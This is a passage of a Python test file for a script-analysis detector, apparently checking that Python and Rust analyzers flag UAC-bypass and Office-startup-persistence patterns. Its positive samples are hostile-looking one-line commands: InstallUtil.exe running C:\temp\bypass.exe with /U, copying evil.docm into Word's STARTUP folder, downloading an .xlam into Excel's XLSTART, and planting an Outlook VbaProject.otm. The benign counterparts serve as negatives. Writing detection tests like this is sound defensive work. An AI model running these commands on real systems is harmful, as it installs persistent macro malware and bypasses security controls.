    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name


def test_installutil_uac_and_office_startup_rules_with_low_fp() -> None:
    positives = (
        (
            r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe "
            r"/logfile= /LogToConsole=false /U C:\temp\bypass.exe"
            "\r\n",
            "installutil-uac.bat",
            "uac_bypass_installutil",
        ),
        (
            r'Copy-Item .\evil.docm "$env:APPDATA\Microsoft\Word\STARTUP\evil.docm"'
            "\n",
            "office-word.ps1",
            "persist_office_startup",
        ),
        (
            r'Invoke-WebRequest -Uri http://x/a.xlam -OutFile '
            r'"$env:APPDATA\Microsoft\Excel\XLSTART\a.xlam"'
            "\n",
            "office-excel.ps1",
            "persist_office_startup",
        ),
        (
            r'Copy-Item .\VbaProject.otm "$env:APPDATA\Microsoft\Outlook\VbaProject.otm"'
            "\n",
            "office-outlook.ps1",
            "persist_office_startup",
        ),
    )
    negatives = (
        (
            r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe "
            r"/U C:\Program Files\App\uninstall.exe"
            "\r\n",
            "installutil-normal.bat",
            "uac_bypass_installutil",
        ),
        (
            r"InstallUtil.exe /LogToConsole=false C:\temp\a.exe"
            "\r\n",
            "installutil-nou.bat",
            "uac_bypass_installutil",
        ),
        (
            r'Get-ChildItem "$env:APPDATA\Microsoft\Excel\XLSTART"'
            "\n",
            "office-read.ps1",
            "persist_office_startup",
        ),
        (
            r'Remove-Item "$env:APPDATA\Microsoft\Word\STARTUP\old.dotm"'
            "\n",
            "office-remove.ps1",
            "persist_office_startup",
        ),
        (
            "Copy-Item C:\\docs\\a.docx C:\\backup\\"
            "\n",
            "office-doc-copy.ps1",
            "persist_office_startup",
        ),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name